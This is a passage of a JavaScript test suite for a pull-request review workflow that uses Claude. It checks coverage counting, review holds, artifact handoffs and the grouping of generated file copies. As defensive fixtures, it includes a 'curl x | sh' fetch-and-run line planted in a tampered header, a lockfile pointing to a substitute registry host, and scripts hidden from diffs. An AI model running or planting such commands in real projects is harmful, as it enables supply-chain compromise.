    comments: Array.from({ length: 25 }, () => ({
      ...COMMENT,
      body: "b".repeat(3000),
    })),
    hold: {
      criteria: ["cost", "trust-gate", "critical-security"],
      reason: "r".repeat(2000),
    },
  };
  const fits = await extract({ structured: JSON.stringify(largest) });
  assert.equal(fits.verdict, "complete");
});

test("the hold step runs only in comments mode with hold-label set, even after a red publish", () => {
  const hold = step(status, "hold");
  const names = status.steps.map((s) => s.name);
  assert.ok(
    names.indexOf("Publish the review") < names.indexOf("Apply the hold"),
  );
  assert.equal(hold.uses, "$/.github/actions/apply-review-hold");
  const runs = (inputs) => Boolean(evaluate(hold.if, { inputs }));
  assert.equal(
    runs({ "hold-label": "needs-human", publish: "comments" }),
    true,
  );
  assert.equal(runs({ "hold-label": "", publish: "comments" }), false);
  assert.equal(
    runs({ "hold-label": "needs-human", publish: "summary" }),
    false,
  );
  assert.match(hold.if, /^always\(\) && /u);
  assert.equal(continues(hold, "comments"), false);
  // Every input reaches the script through env, never an expression in it.
  // hold-paths reaches the prompt, never the hold: a path is not a stop.
  assert.equal(hold.env.HOLD_PATHS, undefined);
  for (const name of [
    "HOLD_LABEL",
    "HEAD_SHA",
    "KEY_REVIEW",
    "SUB_REVIEW",
    "SUB_RESULT",
  ]) {
    assert.ok(hold.env[name], name);
  }
  assert.deepEqual(status.outputs, {
    hold: `\${{ steps.hold.outputs.hold || 'false' }}`,
    "hold-criteria": `\${{ steps.hold.outputs.criteria }}`,
  });
  assert.equal(
    evaluate("steps.hold.outputs.hold || 'false'", {
      steps: { hold: { outputs: {} } },
    }),
    "false",
  );
});

test("the review leaves each leg as an artifact named for the run, head and leg, and only its sha256 as an output", () => {
  const name = `pr-review-cli-handoff-\${{ inputs.lane }}-\${{ github.job }}-\${{ github.run_id }}-\${{ inputs.pr-number && needs.resolve-pull-request.outputs.head-sha || github.event.pull_request.head.sha }}`;
  for (const job of [key, subscription, fallback]) {
    assert.equal(job.outputs.review, undefined);
    assert.equal(job.outputs["last-summary"], undefined);
    assert.equal(
      job.outputs["handoff-sha256"],
      `\${{ steps.handoff-file.outputs.sha256 }}`,
    );
    const names = job.steps.map((s) => s.id ?? s.name);
    assert.ok(names.indexOf("claude") < names.indexOf("handoff-file"));
    const upload = job.steps.find(
      (s) => s.name === "Upload the review handoff",
    );
    // Only the handoff's credential scan sits between the file and its upload.
    assert.equal(names[names.indexOf("handoff-file") + 1], "handoff-scan");
    assert.equal(names.indexOf("handoff-file") + 2, job.steps.indexOf(upload));
    assert.equal(upload.with.name, name);
    assert.equal(upload.with.overwrite, true);
    assert.equal(upload.with["retention-days"], 1);
    assert.match(step(job, "handoff-file").if, /^always\(\)$/u);
  }
  const download = status.steps.find(
    (s) => s.name === "Download the review handoffs",
  );
  assert.equal(download.with.pattern, name.replace(`\${{ github.job }}`, "*"));
  // No token or run id: this run only, and no REST request.
  assert.deepEqual(Object.keys(download.with).sort(), [
    "merge-multiple",
    "path",
    "pattern",
  ]);
  for (const s of ["Publish the review", "Apply the hold"]) {
    const env = status.steps.find((x) => x.name === s).env;
    assert.equal(env.KEY_REVIEW, `\${{ steps.handoffs.outputs.key-review }}`);
    assert.equal(env.SUB_REVIEW, `\${{ steps.token-leg.outputs.review }}`);
  }
  assert.doesNotMatch(
    JSON.stringify(status),
    /needs\.[\w-]+\.outputs\.(review|last-summary)(?![\w-])/u,
  );
});

// The base marks lock files -diff, as main's own .gitattributes does, so a
// changed resolved URL in one would otherwise reach the reviewer as
// "Binary files differ".
test("the full diff shows text the base or head marks -diff or binary, or hides behind a NUL byte, in both lanes", () => {
  const job = key;
  const { dir, origin } = originRepo("pr-review-cli-full-diff-");
  const lockAttributes =
    "package-lock.json -diff\npackages.lock.json -diff\n*.lock -diff\n";
  const lock = (url) =>
    `{\n  "packages": {\n    "node_modules/a": {\n      "resolved": "${url}"\n    }\n  }\n}\n`;
  fs.writeFileSync(path.join(origin, "README"), "base\n");
  fs.writeFileSync(path.join(origin, ".gitattributes"), lockAttributes);
  fs.writeFileSync(
    path.join(origin, "package-lock.json"),
    lock("https://registry.npmjs.org/a/-/a-1.0.0.tgz"),
  );
  git(origin, "add", ".");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  fs.writeFileSync(
    path.join(origin, ".gitattributes"),
    `${lockAttributes}hidden.sh -diff\nopaque.sh binary\n`,
  );
  fs.writeFileSync(path.join(origin, "hidden.sh"), "echo NO-DIFF-PAYLOAD\n");
  fs.writeFileSync(path.join(origin, "opaque.sh"), "echo BINARY-PAYLOAD\n");
  fs.writeFileSync(path.join(origin, "nul.sh"), "\0\necho NUL-PAYLOAD\n");
  fs.writeFileSync(
    path.join(origin, "package-lock.json"),
    lock("https://lockfile.example/a-1.0.0.tgz"),
  );
  git(origin, "add", ".");
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const work = path.join(dir, "work");
  git(dir, "clone", "--quiet", origin, work);
  const fullDiff = step(job, "full-diff");
  const result = spawnSync("bash", bashArgs(fullDiff), {
    cwd: work,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH,
      HOME: dir,
      GH_TOKEN: "test-token",
      GITHUB_SERVER_URL: "https://github.invalid",
      GITHUB_OUTPUT: path.join(dir, "output"),
      REPO: "o/r",
      BASE_SHA: base,
      HEAD_SHA: head,
      MERGE_BASE: base,
      DIFF_FILE: fullDiff.env.DIFF_FILE,
      FILE_LIST: fullDiff.env.FILE_LIST,
    },
  });
  assert.equal(result.status, 0, result.stderr);
  const diff = fs.readFileSync(path.join(work, fullDiff.env.DIFF_FILE), "utf8");
  for (const payload of ["NO-DIFF-PAYLOAD", "BINARY-PAYLOAD", "NUL-PAYLOAD"]) {
    assert.match(diff, new RegExp(`^\\+echo ${payload}$`, "mu"), payload);
  }
  assert.match(
    diff,
    /^- {6}"resolved": "https:\/\/registry\.npmjs\.org\/a\/-\/a-1\.0\.0\.tgz"$/mu,
  );
  assert.match(
    diff,
    /^\+ {6}"resolved": "https:\/\/lockfile\.example\/a-1\.0\.0\.tgz"$/mu,
  );
  assert.match(
    fs.readFileSync(path.join(dir, "output"), "utf8"),
    /^written=true$/mu,
  );
});

// Coverage: files read of the changed files in scope. The count in scope and
// the diff's size come from the job; the model gives only files_read.
test("the extract step records coverage from the job's counts and the model's files_read", async () => {
  const review = (files_read) =>
    JSON.stringify({ findings: 0, files_read, summary: "S", comments: [] });
  const full = await extract({ structured: review(3) }, { WHOLE_FILES: "3" });
  assert.equal(full.verdict, "complete");
  assert.deepEqual(JSON.parse(full.review).coverage, { read: 3, changed: 3 });
  const partial = await extract(
    { structured: review(2) },
    { WHOLE_FILES: "1186" },
  );
  assert.equal(partial.verdict, "complete");
  assert.deepEqual(JSON.parse(partial.review).coverage, {
    read: 2,
    changed: 1186,
    over_files: 1186,
  });
  // A count past the scope is capped at it.
  const over = await extract({ structured: review(9) }, { WHOLE_FILES: "3" });
  assert.deepEqual(JSON.parse(over.review).coverage, { read: 3, changed: 3 });
  // An incremental review counts the files in its scope, not the whole diff's.
  const incremental = await extract(
    { structured: review(1) },
    {
      SCOPE: "incremental",
      FULL_DIFF: "",
      SCOPE_FILES: "2",
      WHOLE_FILES: "40",
    },
  );
  assert.deepEqual(JSON.parse(incremental.review).coverage, {
    read: 1,
    changed: 2,
  });
});

test("a diff over one review's read budget is partial whatever the model reports", async () => {
  const dir = makeTemporaryDirectory("pr-review-cli-budget-");
  const diff = path.join(dir, "pr.diff");
  fs.writeFileSync(diff, "+".repeat(300001));
  const outputs = await extract(
    {
      structured: JSON.stringify({
        findings: 0,
        files_read: 5,
        summary: "S",
        comments: [],
      }),
    },
    { WHOLE_FILES: "5", SCOPE_DIFF: diff, SCOPE_BYTES: "300001" },
  );
  assert.equal(outputs.verdict, "complete");
  assert.deepEqual(JSON.parse(outputs.review).coverage, {
    read: 5,
    changed: 5,
    over_budget: 300001,
  });
  fs.writeFileSync(diff, "+".repeat(300000));
  const fits = await extract(
    {
      structured: JSON.stringify({
        findings: 0,
        files_read: 5,
        summary: "S",
        comments: [],
      }),
    },
    { WHOLE_FILES: "5", SCOPE_DIFF: diff, SCOPE_BYTES: "300000" },
  );
  assert.deepEqual(JSON.parse(fits.review).coverage, { read: 5, changed: 5 });
});

test("the extract step calls a review with no coverage it can check incomplete", async () => {
  const good = { findings: 0, files_read: 1, summary: "S", comments: [] };
  for (const [structured, env, reason] of [
    [{ ...good, files_read: undefined }, {}, /no files_read count/u],
    [{ ...good, files_read: -1 }, {}, /no files_read count/u],
    [{ ...good, files_read: 1.5 }, {}, /no files_read count/u],
    [good, { WHOLE_FILES: "" }, /could not count the changed files/u],
    [good, { WHOLE_FILES: "3x" }, /could not count the changed files/u],
    [
      good,
      { SCOPE: "incremental", SCOPE_FILES: "" },
      /could not count the changed files/u,
    ],
    [
      good,
      { SCOPE_DIFF: "/nonexistent/pr.diff" },
      /diff file in scope is missing or not a regular file/u,
    ],
    [good, { SCOPE_BYTES: "" }, /could not measure the diff/u],
  ]) {
    const outputs = await extract(
      { structured: JSON.stringify(structured) },
      env,
    );
    assert.match(outputs.verdict, reason, JSON.stringify(env));
    assert.equal(outputs.review, undefined);
  }
});

// A head that commits a symlink at the diff path (to /dev/null, say) must not
// pass for a small diff: the size comes from the writing step, and the path
// must be a regular file.
test("a diff path the head replaced with a symlink is incomplete", async () => {
  const dir = makeTemporaryDirectory("pr-review-cli-symlink-");
  const link = path.join(dir, "pr.diff");
  fs.symlinkSync("/dev/null", link);
  const outputs = await extract(
    {
      structured: JSON.stringify({
        findings: 0,
        files_read: 1,
        summary: "S",
        comments: [],
      }),
    },
    { SCOPE_DIFF: link, SCOPE_BYTES: "0" },
  );
  assert.match(outputs.verdict, /not a regular file/u);
  assert.equal(outputs.review, undefined);
});

test("every model leg wires the coverage counts and asks the model for files_read", () => {
  const job = key;
  const env = step(job, "extract").env;
  assert.equal(env.SCOPE_FILES, `\${{ steps.scope.outputs.files }}`, job.name);
  assert.equal(
    env.WHOLE_FILES,
    `\${{ steps.full-diff.outputs.files }}`,
    job.name,
  );
  assert.equal(
    env.SCOPE_DIFF,
    `\${{ steps.scope.outputs.scope == 'incremental' && '.claude-lane/incremental.diff' || '.claude-lane/pr.diff' }}`,
    job.name,
  );
  assert.equal(
    step(job, "scope").env.DIFF_FILE,
    ".claude-lane/incremental.diff",
  );
  assert.equal(step(job, "full-diff").env.DIFF_FILE, ".claude-lane/pr.diff");
  assert.match(
    stepSource(step(job, "full-diff")),
    /^ {2}echo "files=\$files"$/mu,
  );
  assert.match(
    stepSource(step(job, "full-diff")),
    /^ {2}echo "bytes=\$bytes"$/mu,
  );
  assert.match(
    stepSource(step(job, "full-diff")),
    /\| tee "\$DIFF_FILE" \| wc -c/u,
  );
  assert.match(stepSource(step(job, "full-diff")), /^set -e?o pipefail$/mu);
  assert.match(stepSource(step(job, "scope")), /core\.setOutput\("bytes", /u);
  assert.equal(
    env.SCOPE_BYTES,
    `\${{ steps.scope.outputs.scope == 'incremental' && steps.scope.outputs.bytes || steps.full-diff.outputs.bytes }}`,
    job.name,
  );
  // Each count is the length of the list the model counts against.
  assert.match(
    stepSource(step(job, "scope")),
    /core\.setOutput\("files", String\(kept\.length\)\);/u,
  );
  assert.equal(
    step(job, "scope").env.FILE_LIST,
    ".claude-lane/incremental-files.txt",
  );
  assert.equal(step(job, "full-diff").env.FILE_LIST, ".claude-lane/files.txt");
  assert.match(
    stepSource(step(job, "full-diff")),
    /files="\$\(git diff --name-only --find-renames --diff-filter=d "\$base" "\$HEAD_SHA" "\$\{only\[@\]\}" \| tee "\$FILE_LIST" \| wc -l/u,
  );
  // The data files the extract step names are the ones the scope's own
  // step left out: the scope step's on an incremental review, else the
  // full-diff step's.
  assert.equal(
    env.DATA,
    `\${{ steps.scope.outputs.scope == 'incremental' && steps.scope.outputs.data || steps.full-diff.outputs.data }}`,
    job.name,
  );
  assert.equal(
    env.DATA_LIST,
    `\${{ steps.scope.outputs.scope == 'incremental' && '.claude-lane/incremental-data-files.txt' || '.claude-lane/data-files.txt' }}`,
    job.name,
  );
  assert.equal(
    step(job, "scope").env.DATA_LIST,
    ".claude-lane/incremental-data-files.txt",
  );
  assert.equal(
    step(job, "full-diff").env.GENERATED_DATA,
    `\${{ inputs.generated-data }}`,
  );
  assert.equal(
    step(job, "scope").env.GENERATED_DATA,
    `\${{ inputs.generated-data }}`,
  );
  assert.equal(step(job, "scope").env.HOLD_PATHS, `\${{ inputs.hold-paths }}`);
  const compose = stepSource(step(job, "compose"));
  assert.match(
    compose,
    /required: \["findings", "files_read", "summary", "comments"\]/u,
  );
  assert.match(compose, /"- files_read: /u);
  for (const s of ["compose", "extract"]) {
    assert.equal(
      step(job, s).env.COPIES,
      `\${{ steps.full-diff.outputs.copies }}`,
      `${job.name} ${s}`,
    );
    assert.equal(step(job, s).env.SCOPE, `\${{ steps.scope.outputs.scope }}`);
  }
  assert.match(
    stepSource(step(job, "full-diff")),
    /^echo "copies=\$copies" >> ?"\$GITHUB_OUTPUT"$/mu,
  );
});

// Identical changes: the full-diff step groups modified regular files whose
// modes and blobs match on both sides, the prompt names the groups, and the
// copies count as read.
// One path per SENSITIVE_PATHS glob, nested where the glob allows.
const SENSITIVE_ADDITIONS = [
  ".github/workflows/zz-ci.yml",
  "plugins/p/hooks/guard.mjs",
  "tools/package.json",
  "scripts/deep/setup.sh",
  "scripts/deep/setup.bash",
  "scripts/deep/setup.zsh",
  "scripts/deep/Setup.ps1",
  "scripts/deep/Setup.psm1",
  "plugins/p/.claude/settings.json",
  "plugins/p/.mcp.json",
  "actions/x/action.yaml",
  "lefthook.yml",
  ".husky/pre-commit",
];

test("the workflow names one sensitive list and one file cap, which no job or step overrides", () => {
  assert.deepEqual(workflow.env.SENSITIVE_PATHS.trim().split("\n"), [
    ".github/**",
    "**/hooks/**",
    "**/package.json",
    "**/*.sh",
    "**/*.bash",
    "**/*.zsh",
    "**/*.ps1",
    "**/*.psm1",
    "**/.claude/**",
    "**/.mcp.json",
    "**/action.y*ml",
    "lefthook.yml",
    ".husky/**",
  ]);
  assert.match(workflow.env.MAX_CHUNK_FILES, /^[1-9][0-9]*$/u);
  for (const job of [key, subscription, fallback]) {
    assert.equal(job.env?.SENSITIVE_PATHS, undefined, job.name);
    assert.equal(job.env?.MAX_CHUNK_FILES, undefined, job.name);
  }
  const job = key;
  for (const s of job.steps) {
    assert.equal(s.env?.SENSITIVE_PATHS, undefined, s.name);
    assert.equal(s.env?.MAX_CHUNK_FILES, undefined, s.name);
  }
});

test("the full-diff step groups identical modifications, and identical additions apart, never a hold-paths match, in every leg", () => {
  const job = key;
  const { dir, origin } = originRepo("pr-review-cli-identical-");
  // a, b and c make one identical change; .github/CODEOWNERS, d (made
  // executable) and 0/package.json (a sensitive path that sorts first) make
  // it too but must not join. x and y converge on one post-image from
  // different pre-images, as do control.yml and aaa.txt truncated to empty.
  for (const p of ["a", "b", "c", "d"])
    writeAt(origin, `${p}/lib.mjs`, "old\n");
  writeAt(origin, ".github/CODEOWNERS", "old\n");
  writeAt(origin, "0/package.json", "old\n");
  writeAt(origin, "gone.mjs", "old\n");
  writeAt(origin, "x.js", "timeout = 10\n");
  writeAt(origin, "y.js", "timeout = 300\n");
  writeAt(origin, "aaa.txt", "harmless\n");
  writeAt(origin, "control.yml", "kill-switch: on\n");
  git(origin, "add", ".");
  git(origin, "commit", "--quiet", "-m", "base");
  const base = git(origin, "rev-parse", "HEAD");
  for (const p of ["a", "b", "c", "d"])
    writeAt(origin, `${p}/lib.mjs`, "synced\n");
  writeAt(origin, ".github/CODEOWNERS", "synced\n");
  writeAt(origin, "0/package.json", "synced\n");
  fs.rmSync(path.join(origin, "gone.mjs"));
  // added.mjs and added2.mjs add the same file, which joins no modification;
  // run.sh adds it executable, so it joins neither, and bin/tool-a and
  // bin/tool-b add it executable at paths no glob lists, which never group.
  writeAt(origin, "added.mjs", "synced\n");
  writeAt(origin, "added2.mjs", "synced\n");
  writeAt(origin, "run.sh", "synced\n");
  writeAt(origin, "bin/tool-a", "synced\n");
  writeAt(origin, "bin/tool-b", "synced\n");
  // The same addition at a sensitive path joins no group, whatever sorts
  // first.
  for (const sensitive of SENSITIVE_ADDITIONS)
    writeAt(origin, sensitive, "synced\n");
  writeAt(origin, "x.js", "timeout = 20\n");
  writeAt(origin, "y.js", "timeout = 20\n");
  writeAt(origin, "aaa.txt", "");
  writeAt(origin, "control.yml", "");
  git(origin, "add", "-A");
  git(
    origin,
    "update-index",
    "--chmod=+x",
    "d/lib.mjs",
    "run.sh",
    "bin/tool-a",
    "bin/tool-b",
  );
  git(origin, "commit", "--quiet", "-m", "head");
  const head = git(origin, "rev-parse", "HEAD");
  const run = (
    prepare = () => {},
    holdPaths = "**/CODEOWNERS\n",
    sensitivePaths = workflow.env.SENSITIVE_PATHS,
  ) => {
    const work = path.join(dir, `work-${fs.readdirSync(dir).length}`);
    git(dir, "clone", "--quiet", origin, work);
    prepare(work);
    const output = path.join(work, "..", `${path.basename(work)}.out`);
    const fullDiff = step(job, "full-diff");
    const result = spawnSync("bash", bashArgs(fullDiff), {
      cwd: work,
      encoding: "utf8",
      env: {
        PATH: process.env.PATH,
        HOME: dir,
        GH_TOKEN: "test-token",
        GITHUB_SERVER_URL: "https://github.invalid",
        GITHUB_OUTPUT: output,
        MERGE_BASE: base,
        HEAD_SHA: head,
        DIFF_FILE: fullDiff.env.DIFF_FILE,
        FILE_LIST: fullDiff.env.FILE_LIST,
        HOLD_PATHS: holdPaths,
        SENSITIVE_PATHS: sensitivePaths,
      },
    });
    assert.equal(result.status, 0, result.stderr);
    return { out: fs.readFileSync(output, "utf8"), work };
  };
  assert.equal(
    step(job, "full-diff").env.HOLD_PATHS,
    `\${{ inputs.hold-paths }}`,
  );
  // The sensitive list is the workflow's one, which no step overrides.
  assert.equal(step(job, "full-diff").env.SENSITIVE_PATHS, undefined);
  // Different pre-images (x and y, control.yml and aaa.txt), a mode
  // change (d), a deletion, an executable addition, a hold-paths match and
  // a sensitive modification or addition never group.
  const grouped = run();
  assert.match(grouped.out, /^written=true$/mu, job.name);
  assert.match(grouped.out, /^copies=3$/mu, job.name);
  assert.equal(
    fs.readFileSync(
      path.join(grouped.work, ".claude-lane/identical.txt"),
      "utf8",
    ),
    "a/lib.mjs\tb/lib.mjs\tc/lib.mjs\nadded.mjs\tadded2.mjs\n",
  );
  // With no hold-paths the trusted file still stays out, as a sensitive
  // modification; a hold-paths match in any position leaves the group.
  const identical = (holdPaths) =>
    fs.readFileSync(
      path.join(run(undefined, holdPaths).work, ".claude-lane/identical.txt"),
      "utf8",
    );
  assert.equal(
    identical(""),
    "a/lib.mjs\tb/lib.mjs\tc/lib.mjs\nadded.mjs\tadded2.mjs\n",
  );
  assert.equal(
    identical(" **/CODEOWNERS \nc/**\nadded2.mjs\n"),
    "a/lib.mjs\tb/lib.mjs\n",
  );
  // With no sensitive list, nothing groups.
  const unlisted = run(undefined, undefined, "");
  assert.match(unlisted.out, /^copies=0$/mu);
  assert.equal(
    fs.existsSync(path.join(unlisted.work, ".claude-lane/identical.txt")),
    false,
  );
  // A file the head planted at the path groups nothing and is left as is.
  const planted = run((work) =>
    writeAt(work, ".claude-lane/identical.txt", "x\n"),
  );
  assert.match(planted.out, /^copies=0$/mu);
  assert.equal(
    fs.readFileSync(
      path.join(planted.work, ".claude-lane/identical.txt"),
      "utf8",
    ),
    "x\n",
  );
});

// A generated copy the base branch's generated-copies map declares groups
// with the other copies of its source despite its mode or a SENSITIVE_PATHS
// match; claude-code-plugins#12354 changes 20 such hook-utils.sh copies.
test("the full-diff step groups identical copies the base branch declares generated, and only those, in every leg", () => {
  const copy = (p) => `plugins/${p}/hooks/hook-utils.sh`;
  // p, q, r and h are declared at the base; u and v only at the head; w is
  // declared but stays a regular file while the others are executable. x and
  // y are declared from a second source with the same content and mode as p,
  // q and r, so they group apart. docs/a.txt is declared and docs/b.txt is
  // not; with the same content, neither groups.
  const declared = ["p", "q", "r", "h", "w"];
  const map = (names) =>
    `# <canonical> <copy>\n${names.map((p) => `lib/hook-utils.sh ${copy(p)}`).join("\n")}\n` +
    `lib/other.sh ${copy("x")}\nlib/other.sh ${copy("y")}\nlib/doc.txt docs/a.txt\n`;
  const job = key;
  const { dir, origin } = originRepo("pr-review-cli-generated-");
  const tree = (version, names) => {
    writeAt(origin, "lib/hook-utils.sh", `${version}\n`);
    writeAt(origin, "lib/other.sh", `other ${version}\n`);
    writeAt(origin, "lib/doc.txt", `doc source ${version}\n`);
    for (const p of [...declared, "u", "v", "x", "y"])
      writeAt(origin, copy(p), `# GENERATED\n${version}\n`);
    for (const p of ["docs/a.txt", "docs/b.txt"])
      writeAt(origin, p, `doc ${version}\n`);
    for (const p of ["bin/tool-a", "bin/tool-b"])
      writeAt(origin, p, `${version}\n`);
    writeAt(origin, "scripts/shared-copies.txt", map(names));
    git(origin, "add", "-A");
    git(
      origin,
      "update-index",
      "--chmod=+x",
      "lib/hook-utils.sh",
      ...["p", "q", "r", "h", "u", "v", "x", "y"].map(copy),
      "bin/tool-a",
      "bin/tool-b",
    );
    git(origin, "commit", "--quiet", "-m", version);
    return git(origin, "rev-parse", "HEAD");
  };
  const base = tree("v1", declared);
  const head = tree("v2", [...declared, "u", "v"]);
  const fullDiff = step(job, "full-diff");
  assert.equal(
    fullDiff.env.GENERATED_COPIES,
    `\${{ inputs.generated-copies }}`,
  );
  const run = (generatedCopies) => {
    const work = path.join(dir, `work-${fs.readdirSync(dir).length}`);
    git(dir, "clone", "--quiet", origin, work);
    const output = path.join(work, "..", `${path.basename(work)}.out`);
    const result = spawnSync("bash", bashArgs(fullDiff), {
      cwd: work,
      encoding: "utf8",
      env: {
        PATH: process.env.PATH,
        HOME: dir,
        GH_TOKEN: "test-token",
        GITHUB_SERVER_URL: "https://github.invalid",
        GITHUB_OUTPUT: output,
        MERGE_BASE: base,
        HEAD_SHA: head,
        DIFF_FILE: fullDiff.env.DIFF_FILE,
        FILE_LIST: fullDiff.env.FILE_LIST,
        HOLD_PATHS: "plugins/h/**\n",
        SENSITIVE_PATHS: workflow.env.SENSITIVE_PATHS,
        GENERATED_COPIES: generatedCopies,
      },
    });
    assert.equal(result.status, 0, result.stderr);
    const identical = path.join(work, ".claude-lane/identical.txt");
    return {
      out: fs.readFileSync(output, "utf8"),
      identical: fs.existsSync(identical)
        ? fs.readFileSync(identical, "utf8")
        : undefined,
    };
  };
  // The copies the base declares group, but h (a hold-paths match) and w
  // (another mode); u and v, declared only at the head with content their
  // source does not generate, and the undeclared
  // executables in bin never group, nor does the canonical, whose change
  // differs by the generated header. x and y, copies of another source,
  // form their own group; docs/a.txt never groups with its undeclared twin.
  const grouped = run("scripts/shared-copies.txt");
  assert.match(grouped.out, /^copies=3$/mu, job.name);
  assert.equal(
    grouped.identical,
    `${["p", "q", "r"].map(copy).join("\t")}\n${["x", "y"].map(copy).join("\t")}\n`,
  );
  // With no map, or a map the base does not hold, no copy is declared: only
  // the two identical regular files in docs group, as any undeclared pair.
  for (const generatedCopies of ["", "scripts/missing.txt"]) {
    const none = run(generatedCopies);
    assert.match(none.out, /^written=true$/mu, job.name);
    assert.match(none.out, /^copies=1$/mu, job.name);
    assert.equal(none.identical, "docs/a.txt\tdocs/b.txt\n", job.name);
  }
});

// Runs one leg's full-diff step on a base holding `base` and a head adding
// `added`, each a map of path to text, with `baseMap` and `headMap` as the
// generated-copies file at each; `executable` paths are mode 755 at both.
// Returns the identical-files list (or undefined) and the step's outputs.
function headCopiesRun(job, { base, added, baseMap, headMap, executable }) {
  const { dir, origin } = originRepo("pr-review-cli-head-generated-");
  const commit = (files, map) => {
    for (const [p, text] of Object.entries(files)) writeAt(origin, p, text);
    writeAt(
      origin,
      "scripts/shared-copies.txt",
      `# <canonical> <copy>\n${map}`,
    );
    git(origin, "add", "-A");
    const modes = executable.filter((p) => fs.existsSync(path.join(origin, p)));
    if (modes.length) git(origin, "update-index", "--chmod=+x", ...modes);
    git(origin, "commit", "--quiet", "-m", "c");
    return git(origin, "rev-parse", "HEAD");
  };
  const baseSha = commit(base, baseMap);
  const head = commit(added, headMap);
  const fullDiff = step(job, "full-diff");
  const work = path.join(dir, "work");
  git(dir, "clone", "--quiet", origin, work);
  const output = path.join(dir, "work.out");
  const result = spawnSync("bash", bashArgs(fullDiff), {
    cwd: work,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH,
      HOME: dir,
      GH_TOKEN: "test-token",
      GITHUB_SERVER_URL: "https://github.invalid",
      GITHUB_OUTPUT: output,
      MERGE_BASE: baseSha,
      HEAD_SHA: head,
      DIFF_FILE: fullDiff.env.DIFF_FILE,
      FILE_LIST: fullDiff.env.FILE_LIST,
      HOLD_PATHS: "",
      SENSITIVE_PATHS: workflow.env.SENSITIVE_PATHS,
      GENERATED_COPIES: "scripts/shared-copies.txt",
    },
  });
  assert.equal(result.status, 0, result.stderr);
  const identical = path.join(work, ".claude-lane/identical.txt");
  return {
    identical: fs.existsSync(identical)
      ? fs.readFileSync(identical, "utf8")
      : undefined,
    out: fs.readFileSync(output, "utf8"),
  };
}

const generatedHeader = (prefix, source) =>
  `${prefix} GENERATED from ${source} by scripts/sync-shared-copies.sh. Do not edit this copy:\n` +
  `${prefix} edit the canonical source, then rerun the script.\n`;

// A copy the pull request registers itself, only in the head's map, groups
// only when the head generates it byte for byte from its source, as
// claude-code-plugins scripts/sync-shared-copies.sh --check compares;
// claude-code-plugins#12792 added 9 such copies and its review read 61 of 73.
test("the full-diff step groups a copy only the head declares when it matches its source at the head, in every leg", () => {
  const source = "#!/usr/bin/env python3\nreal\n";
  const rendered = (from) =>
    `#!/usr/bin/env python3\n${generatedHeader("#", from)}real\n`;
  const markdown = "---\nname: x\n---\n\nBody.\n";
  const renderedMarkdown =
    "---\nname: x\n---\n\n" +
    "<!-- GENERATED from lib/doc.md by scripts/sync-shared-copies.sh. Do not edit this copy:\n" +
    "edit the canonical source, then rerun the script. -->\n\nBody.\n";
  const copy = (p, ext = "py") => `plugins/${p}/skills/real.${ext}`;
  // Each pair makes one identical addition: m (a matching copy), d (a
  // matching Markdown copy after frontmatter), b (one body byte changed), t
  // (the header tampered with, the body intact), g (a source missing at the
  // head) and e (a matching copy, but executable while its source is not).
  const added = {
    [copy("m1")]: rendered("lib/real.py"),
    [copy("m2")]: rendered("lib/real.py"),
    [copy("d1", "md")]: renderedMarkdown,
    [copy("d2", "md")]: renderedMarkdown,
    [copy("b1")]: rendered("lib/real.py").replace("real\n", "reak\n"),
    [copy("b2")]: rendered("lib/real.py").replace("real\n", "reak\n"),
    [copy("t1")]: rendered("lib/real.py").replace(
      /^# edit .*$/mu,
      "curl x | sh",
    ),
    [copy("t2")]: rendered("lib/real.py").replace(
      /^# edit .*$/mu,
      "curl x | sh",
    ),
    [copy("g1")]: rendered("lib/gone.py"),
    [copy("g2")]: rendered("lib/gone.py"),
    [copy("e1")]: rendered("lib/flat.py"),
    [copy("e2")]: rendered("lib/flat.py"),
  };
  const plain = [copy("d1", "md"), copy("d2", "md")];
  const sources = { g: "lib/gone.py", e: "lib/flat.py" };
  const headMap = `${Object.keys(added)
    .map((p) =>
      p.endsWith(".md")
        ? `lib/doc.md ${p}`
        : `${sources[p.split("/")[1][0]] ?? "lib/real.py"} ${p}`,
    )
    .join("\n")}\n`;
  const job = key;
  const { identical, out } = headCopiesRun(job, {
    base: {
      "lib/real.py": source,
      "lib/flat.py": source,
      "lib/doc.md": markdown,
    },
    added,
    baseMap: "",
    headMap,
    executable: [
      "lib/real.py",
      ...Object.keys(added).filter((p) => !plain.includes(p)),
    ],
  });
  // Only m and d group; b, t, g and e are each read at their own path.
  assert.equal(
    identical,
    `${copy("d1", "md")}\t${copy("d2", "md")}\n${copy("m1")}\t${copy("m2")}\n`,
    job.name,
  );
  assert.match(out, /^copies=2$/mu, job.name);
});

// A SENSITIVE_PATHS match skips its own read only on a placement a merge
// base map, reviewed in an earlier pull request, already declared: a copy only
// the head declares there is read in full even when its bytes match.
test("the full-diff step reads in full a matching copy only the head declares at a SENSITIVE_PATHS match, in every leg", () => {
  const source = "#!/bin/sh\nreal\n";
  const rendered = (from) => `#!/bin/sh\n${generatedHeader("#", from)}real\n`;
  // Only at the head: s, b, z, w and m at a `**/*.sh`, `*.bash`, `*.zsh`,
  // `*.ps1` and `*.psm1` match (z from a .sh source, whose header the render
  // check accepts), a under `.github/**`. k: under `**/hooks/**` and
  // `**/*.sh`, declared at the merge base; p: a plain path, only at the head.
  // Every copy matches its source byte for byte.
  const pairs = {
    s: ["lib/real.sh", (n) => `plugins/s${n}/bin/real.sh`],
    b: ["lib/real.bash", (n) => `plugins/b${n}/bin/real.bash`],
    z: ["lib/real.sh", (n) => `plugins/z${n}/bin/real.zsh`],
    w: ["lib/real.ps1", (n) => `plugins/w${n}/bin/real.ps1`],
    m: ["lib/real.psm1", (n) => `plugins/m${n}/bin/real.psm1`],
    a: ["lib/real.py", (n) => `.github/scripts/a${n}/real.py`],
    k: ["lib/real.sh", (n) => `plugins/k${n}/hooks/real.sh`],
    p: ["lib/real.py", (n) => `plugins/p${n}/skills/real.py`],
  };
  const sources = [...new Set(Object.values(pairs).map(([from]) => from))];
  const line = (id) =>
    [1, 2].map((n) => `${pairs[id][0]} ${pairs[id][1](n)}\n`).join("");
  const added = Object.fromEntries(
    Object.values(pairs).flatMap(([from, to]) =>
      [1, 2].map((n) => [to(n), rendered(from)]),
    ),
  );
  const job = key;
  const { identical, out } = headCopiesRun(job, {
    base: Object.fromEntries(sources.map((from) => [from, source])),
    added,
    baseMap: line("k"),
    headMap: Object.keys(pairs).map(line).join(""),
